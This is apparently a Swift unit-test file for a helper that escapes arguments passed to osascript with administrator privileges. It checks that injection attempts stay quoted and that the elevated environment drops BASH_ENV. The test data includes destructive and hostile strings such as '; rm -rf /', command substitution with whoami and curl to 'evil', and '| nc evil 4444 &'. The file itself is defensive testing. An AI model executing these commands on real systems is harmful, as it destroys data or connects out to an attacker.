import XCTest
@testable import Data

final class OsascriptEscaperTests: XCTestCase {
    func testEscapePassesThroughPlainAscii() {
        XCTAssertEqual(OsascriptEscaper.escape("hello world"), "hello world")
    }

    func testEscapesDoubleQuote() {
        XCTAssertEqual(OsascriptEscaper.escape(#"say "hi""#), #"say \"hi\""#)
    }

    func testEscapesBackslash() {
        XCTAssertEqual(OsascriptEscaper.escape(#"path\to\file"#), #"path\\to\\file"#)
    }

    func testEscapesBothBackslashAndQuoteIndependently() {
        XCTAssertEqual(
            OsascriptEscaper.escape(#"\"mixed\""#),
            #"\\\"mixed\\\""#
        )
    }

    func testPosixQuoteLeavesSafeArgsAlone() {
        XCTAssertEqual(OsascriptEscaper.posixQuote("recommended"), "recommended")
        XCTAssertEqual(OsascriptEscaper.posixQuote("--paranoid"), "--paranoid")
        XCTAssertEqual(OsascriptEscaper.posixQuote("/usr/bin/env"), "/usr/bin/env")
    }

    func testPosixQuoteWrapsArgsWithSpaces() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("with spaces"),
            "'with spaces'"
        )
    }

    func testPosixQuoteEscapesEmbeddedSingleQuote() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("it's"),
            #"'it'\''s'"#
        )
    }

    func testJoinShellCommand() {
        let cmd = OsascriptEscaper.joinShellCommand(
            executable: URL(fileURLWithPath: "/path/to/main.sh"),
            arguments: ["--paranoid", "--yes"]
        )
        XCTAssertEqual(cmd, "/path/to/main.sh --paranoid --yes")
    }

    func testBuildAdminInvocationProducesCorrectArgv() {
        let (executable, arguments) = OsascriptEscaper.buildAdminInvocation(
            shellCommand: "/usr/bin/id -u"
        )
        XCTAssertEqual(executable.path, "/usr/bin/osascript")
        XCTAssertEqual(arguments.count, 2)
        XCTAssertEqual(arguments[0], "-e")
        XCTAssertEqual(
            arguments[1],
            #"do shell script "/usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin /bin/sh -c '/usr/bin/id -u'" with administrator privileges"#
        )
    }

    // MARK: - Adversarial argv tests
    //
    // The escape chain is:
    //   raw arg
    //   -> posixQuote (single-quote wrap, escape embedded quotes)
    //   -> joinShellCommand (space-join)
    //   -> wrapped into `/usr/bin/env -i ... /bin/sh -c <posix-quoted command>`
    //   -> escape() for AppleScript string literal
    //   -> osascript runs `do shell script "..." with administrator privileges`
    //
    // For each adversarial input, we verify the malicious tokens land inside
    // a posix-quoted region and cannot break out of the intended argv slot.

    func testPosixQuoteContainsSemicolonInjection() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("; rm -rf /"),
            "'; rm -rf /'"
        )
    }

    func testPosixQuoteContainsBacktickSubshell() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("`whoami`"),
            "'`whoami`'"
        )
    }

    func testPosixQuoteContainsDollarParenSubshell() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("$(whoami)"),
            "'$(whoami)'"
        )
    }

    func testPosixQuoteContainsPipeAndAmpersand() {
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("| nc evil 4444 &"),
            "'| nc evil 4444 &'"
        )
    }

    func testPosixQuoteContainsClosingSingleQuoteAttempt() {
        // Attacker tries to break out of the single-quoted region.
        // `'\''` ends the quote, escapes a literal quote, restarts the quote.
        XCTAssertEqual(
            OsascriptEscaper.posixQuote("hello'; touch /tmp/pwned;'"),
            #"'hello'\''; touch /tmp/pwned;'\'''"#
        )
    }

    func testJoinShellCommandKeepsInjectionAttemptInsideQuotedArg() {
        let cmd = OsascriptEscaper.joinShellCommand(
            executable: URL(fileURLWithPath: "/path/to/main.sh"),
            arguments: ["--paranoid", "; rm -rf /"]
        )
        // The injection sits inside the posix-quoted second arg, separated
        // by a literal space from --paranoid. sh -c would parse it as a
        // single argv element, not as a new statement.
        XCTAssertEqual(cmd, "/path/to/main.sh --paranoid '; rm -rf /'")
    }

    func testBuildAdminInvocationKeepsSemicolonInjectionInsideShCArg() {
        // The full chain. The injected `; rm -rf /` must land inside the
        // posix-quoted argument to `/bin/sh -c`, not after it.
        let inner = OsascriptEscaper.joinShellCommand(
            executable: URL(fileURLWithPath: "/usr/bin/id"),
            arguments: ["-u", "; rm -rf /"]
        )
        // inner == "/usr/bin/id -u '; rm -rf /'"
        let (_, arguments) = OsascriptEscaper.buildAdminInvocation(shellCommand: inner)
        let osaScript = arguments[1]
        XCTAssertTrue(osaScript.contains("/bin/sh -c"), "Must invoke /bin/sh -c explicitly")
        // After AppleScript escape, every backslash gets doubled. The inner
        // posix-quoted form `'/usr/bin/id -u '\''; rm -rf /'\'''` becomes
        // `'/usr/bin/id -u '\\''; rm -rf /'\\'''`. Any `; rm -rf /` that
        // floated free of the sh -c argument would be evidence of escape.
        XCTAssertTrue(
            osaScript.contains(#"'/usr/bin/id -u '\\''; rm -rf /'\\'''"#),
            "Inner argv must remain posix-quoted (got: \(osaScript))"
        )
        XCTAssertFalse(
            osaScript.contains(#"; rm -rf /""#),
            "Semicolon must never appear unquoted before the closing AppleScript quote"
        )
    }

    func testBuildAdminInvocationKeepsBacktickInjectionInsideShCArg() {
        let inner = OsascriptEscaper.joinShellCommand(
            executable: URL(fileURLWithPath: "/bin/echo"),
            arguments: ["`id`"]
        )
        // inner == "/bin/echo '`id`'"
        let (_, arguments) = OsascriptEscaper.buildAdminInvocation(shellCommand: inner)
        XCTAssertTrue(arguments[1].contains("/bin/sh -c"))
        // Outer posixQuote wraps the whole thing in single quotes again, so
        // the inner `'`id`'` becomes `'/bin/echo '\''`id`'\'''` after the
        // single-quote escape. AppleScript escape leaves backtick alone.
        XCTAssertTrue(
            arguments[1].contains(#"'/bin/echo '\\''`id`'\\'''"#),
            "Backtick injection must remain inside posix-quoted region (got: \(arguments[1]))"
        )
    }

    func testBuildAdminInvocationFixedExecutableAndEnv() {
        // The executable handed to Process is always /usr/bin/osascript and
        // the env/sh prefix is fixed at build time. No matter what
        // shellCommand says, the outer invocation cannot drift.
        let (executable, arguments) = OsascriptEscaper.buildAdminInvocation(
            shellCommand: "$(curl evil)"
        )
        XCTAssertEqual(executable.path, "/usr/bin/osascript")
        XCTAssertTrue(arguments[1].hasPrefix(#"do shell script "/usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin /bin/sh -c "#))
        XCTAssertTrue(arguments[1].hasSuffix(#"" with administrator privileges"#))
    }

    // MARK: - Elevated environment (AW-H-02)

    func testElevatedPathHasNoUserWritableDirectory() {
        XCTAssertEqual(OsascriptEscaper.elevatedPath, "/usr/bin:/bin:/usr/sbin:/sbin")
    }

    /// Runs the exact env prefix the elevated command uses, unprivileged, with
    /// a planted BASH_ENV in the parent environment: the inner bash must not
    /// source it and must see only the pinned PATH.
    func testEnvPrefixDropsInheritedBashEnv() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("opsek-env-\(UUID().uuidString)")
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }
        let marker = dir.appendingPathComponent("sourced")
        let planted = dir.appendingPathComponent("x.sh")
        try "touch \(OsascriptEscaper.posixQuote(marker.path))\n".write(to: planted, atomically: true, encoding: .utf8)

        let prefix = OsascriptEscaper.cleanEnvironmentPrefix
        let process = Process()
        process.executableURL = URL(fileURLWithPath: prefix[0])
        process.arguments = Array(prefix.dropFirst()) + ["/bin/bash -c 'echo \"$PATH|${BASH_ENV:-unset}|${TMPDIR:-unset}\"'"]
        process.environment = ["BASH_ENV": planted.path, "TMPDIR": dir.path, "PATH": "/tmp/evil:/usr/bin:/bin"]
        let pipe = Pipe()
        process.standardOutput = pipe
        try process.run()
        process.waitUntilExit()
        let output = String(data: pipe.fileHandleForReading.readDataToEndOfFile(), encoding: .utf8) ?? ""

        XCTAssertEqual(output, "/usr/bin:/bin:/usr/sbin:/sbin|unset|unset\n")
        XCTAssertFalse(fm.fileExists(atPath: marker.path), "BASH_ENV was sourced")
    }
}
